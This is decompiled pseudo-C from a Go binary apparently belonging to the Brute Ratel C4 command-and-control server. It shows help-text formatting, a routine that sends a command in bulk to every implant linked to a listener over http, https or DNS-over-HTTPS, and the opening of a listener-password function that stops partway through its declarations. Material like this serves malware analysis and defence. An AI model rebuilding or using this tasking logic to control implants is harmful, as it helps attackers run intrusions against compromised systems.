        v87 = runtime.convTstring(v98, v99);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v87;
        v207 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v208 = runtime.concatstring2(0, v118, v107, v207._0, v207._1);
        v118 = v208._0;
        v107 = v208._1;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E90;
        v88 = runtime.convTstring(v129[12], v129[13]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v88;
        v209 = fmt.Sprintf("[+] %-23s: %s\n\n", 15, &v122, 2, 2);
        v210 = runtime.concatstring2(0, v118, v107, v209._0, v209._1);
        v118 = v210._0;
        v107 = v210._1;
        runtime.mapiternext(v127);
        v31 = v107;
        v32 = v118;
      }
      v93 = v31;
      v92 = v32;
    }
    v103 = v93;
    v115 = v92;
    v122 = 0;
    v123 = 0;
    v77 = runtime.convTstring(*v109, v109[1]);
    *(_QWORD *)&v122 = &RTYPE_string;
    *((_QWORD *)&v122 + 1) = v77;
    v78 = runtime.convTstring(v115, v103);
    *(_QWORD *)&v123 = &RTYPE_string;
    *((_QWORD *)&v123 + 1) = v78;
    v194 = fmt.Sprintf("[help] :: [%s]\n\n%s", 18, &v122, 2, 2);
    main.badger_logger(v194._0, v194._1, v112, v101, 0);
    return main.write_websocket(v121, v110);
  }
  if ( v131[12] > (__int64)v211._1 )
  {
    v123 = 0;
    *(_QWORD *)&v122 = &RTYPE_string;
    *((_QWORD *)&v122 + 1) = &sDescription_0;
    v52 = runtime.convTstring(v131[0], v131[1]);
    *(_QWORD *)&v123 = &RTYPE_string;
    *((_QWORD *)&v123 + 1) = v52;
    v178 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
    v115 = v178._0;
    v123 = 0;
    *(_QWORD *)&v122 = &RTYPE_string;
    *((_QWORD *)&v122 + 1) = &off_910E40;
    v53 = runtime.convTstring(v131[4], v131[5]);
    *(_QWORD *)&v123 = &RTYPE_string;
    *((_QWORD *)&v123 + 1) = v53;
    v179 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
    v180 = runtime.concatstring2(0, v115, v178._1, v179._0, v179._1);
    v115 = v180._0;
    v123 = 0;
    *(_QWORD *)&v122 = &RTYPE_string;
    *((_QWORD *)&v122 + 1) = &off_910E50;
    v54 = runtime.convTstring(v131[6], v131[7]);
    *(_QWORD *)&v123 = &RTYPE_string;
    *((_QWORD *)&v123 + 1) = v54;
    v181 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
    v182 = runtime.concatstring2(0, v115, v180._1, v181._0, v181._1);
    v115 = v182._0;
    v123 = 0;
    *(_QWORD *)&v122 = &RTYPE_string;
    *((_QWORD *)&v122 + 1) = &off_910E60;
    v55 = runtime.convTstring(v131[8], v131[9]);
    *(_QWORD *)&v123 = &RTYPE_string;
    *((_QWORD *)&v123 + 1) = v55;
    v183 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
    v184 = runtime.concatstring2(0, v115, v182._1, v183._0, v183._1);
    v115 = v184._0;
    v123 = 0;
    *(_QWORD *)&v122 = &RTYPE_string;
    *((_QWORD *)&v122 + 1) = &off_910E70;
    v56 = runtime.convTstring(v131[10], v131[11]);
    *(_QWORD *)&v123 = &RTYPE_string;
    *((_QWORD *)&v123 + 1) = v56;
    v185 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
    v186 = runtime.concatstring2(0, v115, v184._1, v185._0, v185._1);
    v115 = v186._0;
    v142 = strconv.FormatInt(v131[12], 10);
    LODWORD(v96) = v142._0;
    LODWORD(v97) = v142._1;
    v123 = 0;
    *(_QWORD *)&v122 = &RTYPE_string;
    *((_QWORD *)&v122 + 1) = &sMinimumArgsReq;
    v57 = runtime.convTstring(v96, v97);
    *(_QWORD *)&v123 = &RTYPE_string;
    *((_QWORD *)&v123 + 1) = v57;
    v187 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
    v188 = runtime.concatstring2(0, v115, v186._1, v187._0, v187._1);
    v115 = v188._0;
    v123 = 0;
    *(_QWORD *)&v122 = &RTYPE_string;
    *((_QWORD *)&v122 + 1) = &off_910E90;
    v58 = runtime.convTstring(v131[13], v131[14]);
    *(_QWORD *)&v123 = &RTYPE_string;
    *((_QWORD *)&v123 + 1) = v58;
    v189 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
    v190 = runtime.concatstring2(0, v115, v188._1, v189._0, v189._1);
    v115 = v190._0;
    v122 = 0;
    v123 = 0;
    v59 = runtime.convTstring(*v109, v109[1]);
    *(_QWORD *)&v122 = &RTYPE_string;
    *((_QWORD *)&v122 + 1) = v59;
    v60 = runtime.convTstring(v115, v190._1);
    *(_QWORD *)&v123 = &RTYPE_string;
    *((_QWORD *)&v123 + 1) = v60;
    v191 = fmt.Sprintf("[help] :: [%s]\n\n%s", 18, &v122, 2, 2);
    main.badger_logger(v191._0, v191._1, v112, v101, 0);
    return main.write_websocket(v121, v110);
  }
  if ( v27 != (void *)8 || *(_QWORD *)v28 != 0x706F6F6C656D6974LL )
    goto LABEL_64;
  if ( v211._1 < 3u )
    runtime.panicSliceB(3, v89);
  v162 = strings.Join((char *)v109 + (((3LL - v211._2) >> 63) & 0x30), v211._1 - 3LL, v211._2 - 3LL, &unk_910A68, 1);
  v212 = strings.genSplit(v162._0, v162._1, &unk_910A68, 1, 0, -1);
  result = v212._0;
  if ( v212._1 == 0 )
    runtime.panicIndex(0, 0, 0);
  if ( *(_QWORD *)(v212._0 + 8LL) != 4 || **(_DWORD **)v212._0 != 1886152040 )
  {
    v108 = (_QWORD *)v212._0;
    memset(v132, 0, sizeof(v132));
    v163 = runtime.mapaccess2_faststr(
             &`RTYPE_map[string]main.badger_cmd_struct`,
             qword_B591D0,
             *(_QWORD *)v212._0,
             *(_QWORD *)(v212._0 + 8LL));
    qmemcpy(v132, (const void *)v163._0, sizeof(v132));
    qmemcpy(v130, v132, sizeof(v130));
    if ( v163._1 != 0 )
    {
      if ( v130[12] > (__int64)v212._1 )
      {
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &sDescription_0;
        v43 = runtime.convTstring(v130[0], v130[1]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v43;
        v164 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v115 = v164._0;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E40;
        v44 = runtime.convTstring(v130[4], v130[5]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v44;
        v165 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v166 = runtime.concatstring2(0, v115, v164._1, v165._0, v165._1);
        v115 = v166._0;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E50;
        v45 = runtime.convTstring(v130[6], v130[7]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v45;
        v167 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v168 = runtime.concatstring2(0, v115, v166._1, v167._0, v167._1);
        v115 = v168._0;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E60;
        v46 = runtime.convTstring(v130[8], v130[9]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v46;
        v169 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v170 = runtime.concatstring2(0, v115, v168._1, v169._0, v169._1);
        v115 = v170._0;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E70;
        v47 = runtime.convTstring(v130[10], v130[11]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v47;
        v171 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v172 = runtime.concatstring2(0, v115, v170._1, v171._0, v171._1);
        v115 = v172._0;
        v141 = strconv.FormatInt(v130[12], 10);
        LODWORD(v94) = v141._0;
        LODWORD(v95) = v141._1;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &sMinimumArgsReq;
        v48 = runtime.convTstring(v94, v95);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v48;
        v173 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v174 = runtime.concatstring2(0, v115, v172._1, v173._0, v173._1);
        v115 = v174._0;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E90;
        v49 = runtime.convTstring(v130[13], v130[14]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v49;
        v175 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v176 = runtime.concatstring2(0, v115, v174._1, v175._0, v175._1);
        v115 = v176._0;
        v122 = 0;
        v123 = 0;
        v50 = runtime.convTstring(*v108, v108[1]);
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = v50;
        v51 = runtime.convTstring(v115, v176._1);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v51;
        v177 = fmt.Sprintf("[help] :: [%s]\n\n%s", 18, &v122, 2, 2);
        main.badger_logger(v177._0, v177._1, v112, v101, 0);
        return main.write_websocket(v121, v110);
      }
    }
    else
    {
      main.write_websocket(v121, v110);
    }
    goto LABEL_64;
  }
  return result;
}


/* ---- main.br_blk_cmd  @ ./brute_badger_api.go:2124  ---- */
// main.br_blk_cmd
__int64 __golang main.br_blk_cmd(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  __int64 v13; // rdx
  __int64 *v14; // rdx
  __int64 v15; // r8
  __int64 v16; // rdx
  __int64 *v17; // rdx
  __int64 v18; // r8
  __int64 v19; // rdx
  __int64 v20; // rdx
  __int64 v21; // rax
  __int64 *v22; // r12
  __int64 v23; // r13
  __int64 v24; // r12
  char v25; // bl
  char v26; // al
  __int64 v27; // rcx
  __int64 v28; // rsi
  __int64 v29; // rax
  __int64 *v30; // r12
  __int64 v31; // r13
  __int64 v32; // r12
  __int64 v33; // rax
  __int64 v34; // rdx
  char v35; // cl
  __int64 v36; // rax
  unsigned __int32 v37; // r15d
  __int64 i; // rax
  __int64 v39; // rax
  uint8 *v40; // rcx
  void **v41; // r11
  __int64 v43; // rsi
  _QWORD *v44; // rdx
  _QWORD *v45; // rax
  __int64 v46; // rdx
  void **v47; // r11
  _QWORD *v48; // rax
  __int64 v49; // rdx
  void **v50; // r11
  _QWORD *v51; // rax
  __int64 v52; // rdx
  void **v53; // r11
  _QWORD *v54; // rax
  __int64 v55; // r8
  void **v56; // r11
  __int64 v57; // rbx
  __int64 v58; // rbx
  _QWORD *v59; // rax
  void *v60; // rcx
  _QWORD *v61; // rax
  __int64 v62; // rcx
  void **v63; // r11
  __int64 v64; // rax
  __int64 v65; // rbx
  __int64 v66; // rax
  __int64 v67; // rbx
  char v68; // [rsp+5Dh] [rbp-2D3h]
  char v69; // [rsp+5Eh] [rbp-2D2h]
  char v70; // [rsp+5Fh] [rbp-2D1h]
  __int64 v71; // [rsp+60h] [rbp-2D0h]
  __int64 v72; // [rsp+68h] [rbp-2C8h]
  __int64 v73; // [rsp+70h] [rbp-2C0h]
  __int64 v74; // [rsp+78h] [rbp-2B8h]
  __int64 v75; // [rsp+78h] [rbp-2B8h]
  __int64 v76; // [rsp+80h] [rbp-2B0h]
  __int64 v77; // [rsp+80h] [rbp-2B0h]
  __int64 v78; // [rsp+88h] [rbp-2A8h]
  __int64 v79; // [rsp+90h] [rbp-2A0h] BYREF
  __int64 v80; // [rsp+98h] [rbp-298h]
  __int64 v81; // [rsp+A0h] [rbp-290h]
  char v82[32]; // [rsp+A8h] [rbp-288h] BYREF
  char v83[32]; // [rsp+C8h] [rbp-268h] BYREF
  char v84[32]; // [rsp+E8h] [rbp-248h] BYREF
  __int64 v85; // [rsp+108h] [rbp-228h]
  __int64 v86; // [rsp+110h] [rbp-220h]
  __int64 v87; // [rsp+118h] [rbp-218h]
  __int64 v88; // [rsp+120h] [rbp-210h]
  __int64 v89; // [rsp+128h] [rbp-208h]
  __int64 v90; // [rsp+130h] [rbp-200h]
  __int64 v91; // [rsp+138h] [rbp-1F8h]
  __int64 v92; // [rsp+140h] [rbp-1F0h]
  __int64 v93; // [rsp+148h] [rbp-1E8h]
  __int64 v94; // [rsp+150h] [rbp-1E0h]
  uint8 *v95; // [rsp+158h] [rbp-1D8h]
  __int64 v96; // [rsp+160h] [rbp-1D0h]
  __int64 v97; // [rsp+168h] [rbp-1C8h]
  __int64 v98; // [rsp+170h] [rbp-1C0h]
  __int128 v99; // [rsp+178h] [rbp-1B8h] BYREF
  __int128 v100; // [rsp+188h] [rbp-1A8h] BYREF
  __int128 v101; // [rsp+198h] [rbp-198h]
  __int128 v102; // [rsp+1A8h] [rbp-188h]
  _QWORD v103[12]; // [rsp+1B8h] [rbp-178h] BYREF
  _BYTE v104[280]; // [rsp+218h] [rbp-118h] BYREF
  __int64 v105; // [rsp+338h] [rbp+8h]
  __int64 v106; // [rsp+340h] [rbp+10h]
  __int64 v107; // [rsp+340h] [rbp+10h]
  __int64 v108; // [rsp+348h] [rbp+18h]
  __int64 v109; // [rsp+348h] [rbp+18h]
  __int64 v110; // [rsp+350h] [rbp+20h]
  __int64 v111; // [rsp+358h] [rbp+28h]
  `struct { F uintptr; .autotmp_73 string }` *`p_struct { F uintptr; .autotmp_73 string }`; // 0:rax.8
  _2__DWORDs v113; // 0:krA0_8.8
  __QWORD__BYTE v114; // 0:kr00_16.16
  __QWORD__BYTE v115; // 0:kr10_16.16
  __QWORD__BYTE v116; // 0:kr20_16.16
  __QWORD__BYTE v117; // 0:kr30_16.16
  _2__QWORDs v118; // 0:kr50_16.16
  _2__QWORDs v119; // 0:kr60_16.16
  _2__QWORDs v120; // 0:kr70_16.16
  _2__QWORDs v121; // 0:kr80_16.16
  __QWORD__BYTE v122; // 0:kr90_16.16

  while ( (unsigned __int64)&v79 <= *(_QWORD *)(v5 + 16) )
  {
    v105 = a1;
    v107 = a2;
    v109 = a3;
    v110 = a4;
    v111 = a5;
    runtime.morestack_noctxt();
    a1 = v105;
    a2 = v107;
    a3 = v109;
    a4 = v110;
    a5 = v111;
  }
  v108 = a3;
  v106 = a2;
  v98 = a4;
  v97 = a5;
  v81 = a1;
  v86 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v86, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v86, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v96 = runtime.convT64(v81);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v86, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v96;
    *v12 = (void *)v96;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v96;
  }
  v10[1] = v11;
  v114 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v97, "blkconfig", 9);
  if ( v114._1 != 0 )
  {
    v13 = *(RTYPE **)v114._0 == &`RTYPE_map[string]interface {}` ? *(_QWORD *)(v114._0 + 8LL) : 0LL;
    if ( *(RTYPE **)v114._0 == &`RTYPE_map[string]interface {}` )
    {
      v89 = v13;
      v115 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v13, "listener", 8);
      if ( v115._1 != 0 )
      {
        if ( *(RTYPE **)v115._0 == &RTYPE_string )
        {
          v14 = *(__int64 **)(v115._0 + 8LL);
          v15 = *v14;
          v16 = v14[1];
        }
        else
        {
          v16 = 0;
          v15 = 0;
        }
        if ( *(RTYPE **)v115._0 == &RTYPE_string )
        {
          v73 = v16;
          v90 = v15;
          v116 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v89, &unk_84C135, 3);
          if ( v116._1 != 0 )
          {
            if ( *(RTYPE **)v116._0 == &RTYPE_string )
            {
              v17 = *(__int64 **)(v116._0 + 8LL);
              v18 = *v17;
              v19 = v17[1];
            }
            else
            {
              v19 = 0;
              v18 = 0;
            }
            if ( *(RTYPE **)v116._0 == &RTYPE_string && v19 != 0 )
            {
              v72 = v19;
              v87 = v18;
              if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
                `sync.(*Mutex).lockSlow`(&stru_B898E8);
              v117 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v90, v73);
              if ( v117._1 != 0
                && (*(RTYPE **)v117._0 != &`RTYPE_map[string]interface {}`
                  ? (v20 = 0)
                  : (v20 = *(_QWORD *)(v117._0 + 8LL)),
                    *(RTYPE **)v117._0 == &`RTYPE_map[string]interface {}`) )
              {
                v88 = v20;
                v21 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v20, "host", 4);
                if ( *(RTYPE **)v21 == &RTYPE_string )
                {
                  v22 = *(__int64 **)(v21 + 8);
                  v23 = *v22;
                  v24 = v22[1];
                }
                else
                {
                  v24 = 0;
                  v23 = 0;
                }
                if ( *(RTYPE **)v21 == &RTYPE_string )
                {
                  v76 = v24;
                  v92 = v23;
                  v29 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v88, "port", 4);
                  if ( *(RTYPE **)v29 == &RTYPE_string )
                  {
                    v30 = *(__int64 **)(v29 + 8);
                    v31 = *v30;
                    v32 = v30[1];
                  }
                  else
                  {
                    v32 = 0;
                    v31 = 0;
                  }
                  if ( *(RTYPE **)v29 == &RTYPE_string )
                  {
                    v74 = v32;
                    v91 = v31;
                    v33 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v88, &unk_84C0FF, 3);
                    if ( *(RTYPE **)v33 == &RTYPE_bool )
                    {
                      v70 = **(_BYTE **)(v33 + 8);
                      v25 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v88, "dnshost-lntdll", 7)._1;
                      v26 = v70;
                    }
                    else
                    {
                      v26 = 0;
                      v25 = 0;
                    }
                    v32 = v74;
                    v31 = v91;
                  }
                  else
                  {
                    v25 = 0;
                    v26 = 0;
                  }
                  v27 = v32;
                  v28 = v31;
                  v24 = v76;
                  v23 = v92;
                }
                else
                {
                  v25 = 0;
                  v26 = 0;
                  v27 = 0;
                  v28 = 0;
                }
                v34 = v27;
                v35 = v26;
                v36 = v24;
              }
              else
              {
                v36 = 0;
                v23 = 0;
                v25 = 0;
                v35 = 0;
                v34 = 0;
                v28 = 0;
              }
              v37 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
              if ( v37 != 0 )
              {
                v77 = v36;
                v92 = v23;
                v75 = v34;
                v91 = v28;
                v68 = v35;
                v69 = v25;
                `sync.(*Mutex).unlockSlow`(&stru_B898E8, v37);
                v36 = v77;
                v35 = v68;
                v34 = v75;
                v25 = v69;
                v28 = v91;
                v23 = v92;
              }
              if ( v36 != 0 && v34 != 0 )
              {
                if ( v25 != 0 )
                {
                  v120 = runtime.concatstring4(v84, "doh://", 6, v23, v36, &unk_90EFD8, 1, v28, v34);
                  v64 = v120._0;
                  v65 = v120._1;
                }
                else if ( v35 != 0 )
                {
                  v118 = runtime.concatstring4(v83, "https://", 8, v23, v36, &unk_90EFD8, 1, v28, v34);
                  v64 = v118._0;
                  v65 = v118._1;
                }
                else
                {
                  v119 = runtime.concatstring4(v82, "http://", 7, v23, v36, &unk_90EFD8, 1, v28, v34);
                  v64 = v119._0;
                  v65 = v119._1;
                }
                v79 = v65;
                v93 = v64;
                if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
                  `sync.(*Mutex).lockSlow`(&stru_B898E8);
                memset(v103, 0, sizeof(v103));
                runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B590B0, v103);
                for ( i = 0; ; i = v80 )
                {
                  v78 = i;
                  if ( v103[0] == 0 )
                    break;
                  if ( *(RTYPE **)v103[1] == &`RTYPE_map[string]interface {}` )
                    v43 = *(_QWORD *)(v103[1] + 8LL);
                  else
                    v43 = 0;
                  if ( *(RTYPE **)v103[1] == &`RTYPE_map[string]interface {}` )
                  {
                    v71 = *(_QWORD *)(v103[0] + 8LL);
                    v85 = *(_QWORD *)v103[0];
                    v122 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v43, "b_c2", 4);
                    if ( v122._1 != 0 )
                    {
                      if ( *(RTYPE **)v122._0 != &RTYPE_string )
                        runtime.panicdottypeE(*(_QWORD *)v122._0, &RTYPE_string, &`RTYPE_interface {}`);
                      v44 = *(_QWORD **)(v122._0 + 8LL);
                      if ( v44[1] == v79 )
                      {
                        if ( (unsigned __int8)runtime.memequal(v93, *v44, v79) != 0 )
                        {
                          v100 = 0;
                          v101 = 0;
                          v102 = 0;
                          memset(v104, 0, 272);
                          *(_QWORD *)&v101 = v104;
                          HIDWORD(v100) = runtime.fastrand();
                          v96 = runtime.convT64(v81);
                          v45 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, &v100, "task", 4);
                          *v45 = &RTYPE_int;
                          if ( dword_B89DB0 != 0 )
                          {
                            v47 = runtime.gcWriteBarrier2();
                            v46 = v96;
                            *v47 = (void *)v96;
                            v47[1] = (void *)v45[1];
                          }
                          else
                          {
                            v46 = v96;
                          }
                          v45[1] = v46;
                          v94 = runtime.makemap_small(v45);
                          v96 = runtime.convTstring(v85, v71);
                          v48 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v94, "badger", 6);
                          *v48 = &RTYPE_string;
                          if ( dword_B89DB0 != 0 )
                          {
                            v50 = runtime.gcWriteBarrier2();
                            v49 = v96;
                            *v50 = (void *)v96;
                            v50[1] = (void *)v48[1];
                          }
                          else
                          {
                            v49 = v96;
                          }
                          v48[1] = v49;
                          v96 = runtime.convTstring(v87, v72);
                          v51 = (_QWORD *)runtime.mapassign_faststr(
                                            &`RTYPE_map[string]interface {}`,
                                            v94,
                                            &unk_84C135,
                                            3);
                          *v51 = &RTYPE_string;
                          if ( dword_B89DB0 != 0 )
                          {
                            v53 = runtime.gcWriteBarrier2();
                            v52 = v96;
                            *v53 = (void *)v96;
                            v53[1] = (void *)v51[1];
                          }
                          else
                          {
                            v52 = v96;
                          }
                          v51[1] = v52;
                          v54 = (_QWORD *)runtime.mapassign_faststr(
                                            &`RTYPE_map[string]interface {}`,
                                            &v100,
                                            "bgr_cmd",
                                            7);
                          *v54 = &`RTYPE_map[string]interface {}`;
                          if ( dword_B89DB0 != 0 )
                          {
                            v56 = runtime.gcWriteBarrier2();
                            v55 = v94;
                            *v56 = (void *)v94;
                            v56[1] = (void *)v54[1];
                          }
                          else
                          {
                            v55 = v94;
                          }
                          v54[1] = v55;
                          v57 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
                          if ( (_DWORD)v57 != 0 )
                            `sync.(*Mutex).unlockSlow`(&stru_B898E8, v57);
                          main.br_set_bgr_cmd(v81, v106, v108, v98, (__int64)&v100);
                          if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
                            `sync.(*Mutex).lockSlow`(&stru_B898E8);
                          i = v78 + 1;
                        }
                        else
                        {
                          i = v78;
                        }
                      }
                      else
                      {
                        i = v78;
                      }
                    }
                    else
                    {
                      i = v78;
                    }
                  }
                  v80 = i;
                  runtime.mapiternext(v103);
                }
                v58 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
                if ( (_DWORD)v58 != 0 )
                  `sync.(*Mutex).unlockSlow`(&stru_B898E8, v58);
                v59 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v86, "status", 6);
                *v59 = &RTYPE_bool;
                if ( dword_B89DB0 != 0 )
                {
                  v60 = (void *)v59[1];
                  *runtime.gcWriteBarrier1() = v60;
                }
                v59[1] = &unk_B2D6C8;
                v113 = strconv.FormatInt(v78, 10);
                LODWORD(v66) = v113._0;
                LODWORD(v67) = v113._1;
                v96 = runtime.convTstring(v66, v67);
                v61 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v86, "badger_count", 12);
                *v61 = &RTYPE_string;
                if ( dword_B89DB0 != 0 )
                {
                  v63 = runtime.gcWriteBarrier2();
                  v62 = v96;
                  *v63 = (void *)v96;
                  v63[1] = (void *)v61[1];
                }
                else
                {
                  v62 = v96;
                }
                v61[1] = v62;
              }
              else
              {
                v99 = 0;
                v39 = runtime.convTstring(v90, v73);
                *(_QWORD *)&v99 = &RTYPE_string;
                *((_QWORD *)&v99 + 1) = v39;
                v121 = fmt.Sprintf("Listener [%s] not found", 23, &v99, 1, 1);
                v81 = v121._1;
                v95 = (uint8 *)v121._0;
                `p_struct { F uintptr; .autotmp_73 string }` = (`struct { F uintptr; .autotmp_73 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_73 string }`);
                `p_struct { F uintptr; .autotmp_73 string }`->.F = (uintptr)main.br_blk_cmd.func1;
                `p_struct { F uintptr; .autotmp_73 string }`->.autotmp_73.len = v81;
                if ( dword_B89DB0 != 0 )
                {
                  v41 = runtime.gcWriteBarrier1();
                  v40 = v95;
                  *v41 = v95;
                }
                else
                {
                  v40 = v95;
                }
                `p_struct { F uintptr; .autotmp_73 string }`->.autotmp_73.str = v40;
                runtime.newproc(`p_struct { F uintptr; .autotmp_73 string }`);
              }
            }
          }
        }
      }
    }
  }
  return main.write_websocket(v98, v86);
}


/* ---- main.br_blk_cmd.func1  @ ./brute_badger_api.go:2190  ---- */


/* ---- main.br_listener_passwd  @ ./brute_badger_api.go:2204  ---- */
// main.br_listener_passwd
__int64 __golang main.br_listener_passwd(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  __int64 v13; // rax
  __int64 v14; // rdx
  RTYPE *v15; // rdx
  RTYPE *v16; // rdx
  _QWORD *v17; // rsi
  __int64 v18; // rax
  __int64 v20; // rcx
  __int64 v21; // rcx
  __int64 v22; // rax
  _QWORD *v23; // rax
  __int64 v24; // rcx
  void **v25; // r11
  RTYPE *v26; // rdx
  __int64 v27; // rax
  _QWORD *v28; // rax
  __int64 v29; // rsi
  void **v30; // r11
  RTYPE *v31; // rcx
  void **v32; // r11
  __int64 v33; // rbx
  _QWORD *v34; // rax
  void *v35; // rdx
  _QWORD *v36; // rax
  void *v37; // rcx
  _QWORD *v38; // rax
  __int64 v39; // rcx
  void **v40; // r11
  __int64 v41; // rax
  uint8 *v42; // rcx
  void **v43; // r11
  __int64 *v44; // rax
  _QWORD *v45; // rax
  void *v46; // rcx
  void **v47; // r11
  __int64 v48; // rbx
  _QWORD *v49; // rax
  void *v50; // rdx
  _QWORD *v51; // rax
  void *v52; // rcx
  _QWORD *v53; // rax
  __int64 v54; // rdx
  void **v55; // r11
  _QWORD *v56; // rax
  __int64 v57; // rcx
  void **v58; // r11
  RTYPE **v59; // rax
  RTYPE *v60; // [rsp+38h] [rbp-120h]
  __int64 v61; // [rsp+40h] [rbp-118h]
  RTYPE *v62; // [rsp+48h] [rbp-110h]
  __int64 v63; // [rsp+50h] [rbp-108h]
  RTYPE *v64; // [rsp+58h] [rbp-100h]
  __int64 v65; // [rsp+60h] [rbp-F8h]
  __int64 v66; // [rsp+68h] [rbp-F0h]
  __int64 v67; // [rsp+70h] [rbp-E8h]
  __int64 v68; // [rsp+78h] [rbp-E0h]
  __int64 v69; // [rsp+80h] [rbp-D8h]
  __int64 v70; // [rsp+88h] [rbp-D0h]
  __int64 v71; // [rsp+88h] [rbp-D0h]
  __int64 v72; // [rsp+88h] [rbp-D0h]
  __int64 v73; // [rsp+90h] [rbp-C8h] BYREF
  RTYPE *v74; // [rsp+98h] [rbp-C0h]
  __int64 v75; // [rsp+A0h] [rbp-B8h]
  _QWORD *v76; // [rsp+A8h] [rbp-B0h]
  __int64 v77; // [rsp+B0h] [rbp-A8h]
  __int64 v78; // [rsp+B8h] [rbp-A0h]
  void *v79; // [rsp+C0h] [rbp-98h]
  __int64 v80; // [rsp+C8h] [rbp-90h]
  __int64 v81; // [rsp+D0h] [rbp-88h]
  __int64 v82; // [rsp+D8h] [rbp-80h]
